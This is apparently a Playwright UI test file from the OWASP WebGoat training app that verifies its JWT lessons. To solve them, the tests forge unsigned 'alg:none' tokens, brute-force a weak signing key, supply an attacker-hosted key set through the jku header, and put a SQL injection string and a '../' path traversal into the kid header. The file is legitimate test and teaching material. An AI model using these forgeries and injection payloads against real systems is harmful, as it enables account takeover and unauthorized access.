/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;
import static org.assertj.core.api.Assertions.assertThat;

import com.microsoft.playwright.Browser;
import com.microsoft.playwright.Locator;
import com.microsoft.playwright.Page;
import com.microsoft.playwright.options.AriaRole;
import com.microsoft.playwright.options.FilePayload;
import io.jsonwebtoken.Header;
import io.jsonwebtoken.JwsHeader;
import io.jsonwebtoken.JwtBuilder;
import io.jsonwebtoken.JwtException;
import io.jsonwebtoken.Jwts;
import io.jsonwebtoken.SignatureAlgorithm;
import io.jsonwebtoken.impl.TextCodec;
import java.nio.charset.StandardCharsets;
import java.security.KeyPairGenerator;
import java.security.interfaces.RSAPublicKey;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Date;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.regex.Pattern;
import org.jose4j.jwk.JsonWebKeySet;
import org.jose4j.jwk.RsaJsonWebKey;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Tag;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.lessons.jwt.JWTSecretKeyEndpoint;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.demo.Demo;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;
import org.owasp.webgoat.playwright.webgoat.helpers.Navigation;

class JWTLessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("JWT");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  @Test
  @DisplayName("the decoded token contains the username")
  void decodeToken() {
    lesson.goToPage(4);
    lesson.field("jwt-encode-user").fill("wrong");
    lesson.button("Submit").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(4);

    lesson.field("jwt-encode-user").fill("user");
    lesson.button("Submit").click();
    lesson.assertSolved(4);
  }

  @Tag(Demo.NOT_IN_DEMO)
  @Test
  @DisplayName("the image, description and vote button are next to each other")
  void votingLayout() {
    lesson.getPage().setViewportSize(1600, 1000);
    lesson.goToPage(6);
    assertThat(votingItems()).hasCount(4);
    for (var item : votingItems().all()) {
      var image = item.locator("img").boundingBox();
      var title = item.locator(".list-group-item-heading").boundingBox();
      var button = item.getByRole(AriaRole.BUTTON).boundingBox();
      assertThat(title.x).isGreaterThan(image.x + image.width);
      assertThat(button.x).isGreaterThan(title.x + title.width);
    }
  }

  @Test
  @DisplayName("a guest cannot vote, a user can")
  void vote() {
    var messages = new ArrayList<String>();
    lesson
        .getPage()
        .onDialog(
            dialog -> {
              messages.add(dialog.message());
              dialog.accept();
            });
    lesson.goToPage(6);
    var item = votingItems().filter(new Locator.FilterOptions().setHasText("Photo comments"));
    item.getByRole(AriaRole.BUTTON).click();
    assertThat(messages).singleElement().asString().contains("not allowed to vote");

    changeUser("Tom");
    var votes = item.locator("h2");
    assertThat(votes).isVisible();
    int before = Integer.parseInt(votes.textContent().replaceAll("\\D", ""));
    item.getByRole(AriaRole.BUTTON).click();
    assertThat(votes).containsText(String.valueOf(before + 1));
  }

  @Test
  @DisplayName("a token without signature makes Tom an administrator")
  void resetVotes() {
    lesson.goToPage(6);
    changeUser("Tom");
    var reset = lesson.button("Reset votes");
    reset.click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(6);

    var context = lesson.getPage().context();
    var cookie =
        context.cookies().stream()
            .filter(c -> c.name.equals("access_token"))
            .findFirst()
            .orElseThrow();
    cookie.value = unsignedToken("{\"admin\":\"true\",\"user\":\"Tom\"}");
    context.addCookies(List.of(cookie));
    reset.click();

    lesson.assertSolved(6);
  }

  @Test
  @DisplayName("the quiz marks wrong and correct answers")
  void solveQuiz() {
    lesson.goToPage(8);
    lesson.answerQuiz(1, 1);
    assertThat(lesson.quizQuestions("incorrect")).hasCount(1);
    lesson.assertNotSolved(8);

    lesson.answerQuiz(0, 1);
    assertThat(lesson.quizQuestions("correct")).hasCount(2);
    lesson.assertSolved(8);
  }

  @Test
  @DisplayName("the weak key can be found and signs another token")
  void findWeakKey() {
    lesson.goToPage(11);
    var element = lesson.getVisibleLessonPage().locator("#secrettoken");
    assertThat(element).containsText(Pattern.compile("\\w+\\.\\w+\\.\\S+"));
    var token = element.textContent().trim();
    lesson.field("token").fill(token);
    lesson.button("Submit token").click();
    assertThat(lesson.feedback()).containsText("Tom");
    lesson.assertNotSolved(11);

    var key = findKey(token);
    lesson.field("token").fill(token("WebGoat").signWith(SignatureAlgorithm.HS256, key).compact());
    lesson.button("Submit token").click();

    lesson.assertSolved(11);
  }

  @Test
  @DisplayName("the cart calculates the total and Tom pays with a token without signature")
  void payAsTom() {
    lesson.goToPage(13);
    var page = lesson.getVisibleLessonPage();
    page.locator("#quantity1").fill("4");
    page.locator("#quantity1").blur();
    assertThat(page.locator("#totalPrice1")).hasText("19.48");
    assertThat(page.locator("#totalJwt")).hasText("36.40");
    page.locator("#quantity1").fill("wrong");
    page.locator("#quantity1").blur();
    assertThat(page.locator("#quantity1")).hasValue("1");

    lesson.getPage().waitForFunction("() => localStorage.getItem('access_token')");
    lesson.button("Checkout").click();
    assertThat(lesson.feedback()).containsText("Jerry");
    lesson.assertNotSolved(13);

    lesson
        .getPage()
        .evaluate(
            "token => localStorage.setItem('access_token', token)",
            unsignedToken("{\"admin\":\"false\",\"user\":\"Tom\"}"));
    lesson.button("Checkout").click();

    lesson.assertSolved(13);
  }

  @Test
  @DisplayName("the token uses a key from WebWolf")
  void useOwnKeySet() throws Exception {
    lesson.goToPage(16);
    follow("**/JWT/jku/follow/Tom");
    lesson.button("Delete").last().click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(16);

    var generator = KeyPairGenerator.getInstance("RSA");
    generator.initialize(2048);
    var keys = generator.generateKeyPair();
    var keySet = new JsonWebKeySet(new RsaJsonWebKey((RSAPublicKey) keys.getPublic())).toJson();
    var webWolf = lesson.getPage().context().newPage();
    Navigation.navigate(webWolf, webWolfURL("files"));
    webWolf
        .locator("input[type=file]")
        .setInputFiles(
            new FilePayload(
                "jwks.json", "application/json", keySet.getBytes(StandardCharsets.UTF_8)));
    webWolf.getByText("Upload files").click();
    assertThat(webWolf.getByText("jwks.json", new Page.GetByTextOptions().setExact(true)))
        .isVisible();
    webWolf.close();

    var keySetUrl = webWolfURL("files/%s/jwks.json".formatted(Authentication.getSylvester().name()));
    var header =
        new HashMap<String, Object>(
            Map.of(Header.TYPE, Header.JWT_TYPE, JwsHeader.JWK_SET_URL, keySetUrl));
    deleteTom(
        "jku",
        token("Tom")
            .setHeader(header)
            .signWith(SignatureAlgorithm.RS256, keys.getPrivate())
            .compact());

    lesson.assertSolved(16);
  }

  @Test
  @DisplayName("the key id is injectable and returns a known key")
  void injectKeyId() {
    lesson.goToPage(18);
    follow("**/JWT/kid/follow/Tom");
    lesson.button("Delete").last().click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(18);

    var key = "deletingTom";
    var keyId =
        "hacked' UNION select '%s' from INFORMATION_SCHEMA.SYSTEM_USERS --".formatted(key);
    var header =
        new HashMap<String, Object>(
            Map.of(Header.TYPE, Header.JWT_TYPE, JwsHeader.KEY_ID, keyId));
    deleteTom(
        "kid",
        token("Tom").setHeader(header).signWith(SignatureAlgorithm.HS256, key).compact());

    lesson.assertSolved(18);
  }

  @Test
  @DisplayName("a key id with ../ signs the token with the content of another file")
  void traverseKeyId() {
    lesson.goToPage(19);
    lesson.button("Delete").last().click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(19);

    var unknownKey =
        new HashMap<String, Object>(
            Map.of(Header.TYPE, Header.JWT_TYPE, JwsHeader.KEY_ID, "unknown"));
    deleteTom(
        "kid-path",
        token("Tom").setHeader(unknownKey).signWith(SignatureAlgorithm.HS256, "x".getBytes(StandardCharsets.UTF_8))
            .compact());
    assertThat(lesson.output()).containsText("/opt/webgoat/keys/unknown");

    var header =
        new HashMap<String, Object>(
            Map.of(
                Header.TYPE,
                Header.JWT_TYPE,
                JwsHeader.KEY_ID,
                "../../../proc/sys/kernel/randomize_va_space"));
    deleteTom(
        "kid-path",
        token("Tom")
            .setHeader(header)
            .signWith(SignatureAlgorithm.HS256, "2".getBytes(StandardCharsets.UTF_8))
            .compact());

    lesson.assertSolved(19);
  }

  private Locator votingItems() {
    return lesson.getVisibleLessonPage().locator("#votesList .list-group-item");
  }

  private void changeUser(String user) {
    assertThat(votingItems()).hasCount(4);
    lesson.button("Change user").click();
    lesson
        .getPage()
        .waitForResponse(
            "**/JWT/votings",
            () -> lesson.getVisibleLessonPage().getByText(user, exact()).click());
    assertThat(lesson.getVisibleLessonPage().locator("#name")).hasText(user);
    assertThat(votingItems()).hasCount(4);
  }

  private Locator.GetByTextOptions exact() {
    return new Locator.GetByTextOptions().setExact(true);
  }

  private void follow(String url) {
    lesson.getPage().waitForResponse(url, () -> lesson.button("Follow").click());
    assertThat(lesson.getVisibleLessonPage().locator("[id^='toast']")).containsText("following Tom");
  }

  private void deleteTom(String claim, String token) {
    lesson
        .getVisibleLessonPage()
        .locator("form.attack-form")
        .evaluate(
            "(form, token) => form.setAttribute('action',"
                + " form.getAttribute('action').replace(/token=.*/, 'token=' + token))",
            token);
    var response =
        lesson
            .getPage()
            .waitForResponse(
                "**/JWT/%s/delete?token=*".formatted(claim),
                () -> lesson.button("Delete").last().click());
    assertThat(response.request().url()).endsWith(token);
  }

  private String findKey(String token) {
    for (var secret : JWTSecretKeyEndpoint.SECRETS) {
      var key = TextCodec.BASE64.encode(secret);
      try {
        Jwts.parser().setSigningKey(key).parse(token);
        return key;
      } catch (JwtException e) {
        // not this key
      }
    }
    throw new AssertionError("No key for " + token);
  }

  private JwtBuilder token(String username) {
    return Jwts.builder()
        .setIssuer("WebGoat Token Builder")
        .setAudience("webgoat.org")
        .setIssuedAt(new Date())
        .setExpiration(Date.from(Instant.now().plusSeconds(60)))
        .setSubject("tom@webgoat.org")
        .claim("username", username)
        .claim("Email", "tom@webgoat.org")
        .claim("Role", new String[] {"Manager", "Project Administrator"});
  }

  private String unsignedToken(String claims) {
    return encode("{\"alg\":\"none\"}") + "." + encode(claims) + ".";
  }

  private String encode(String json) {
    return Base64.getUrlEncoder()
        .withoutPadding()
        .encodeToString(json.getBytes(StandardCharsets.UTF_8));
  }
}
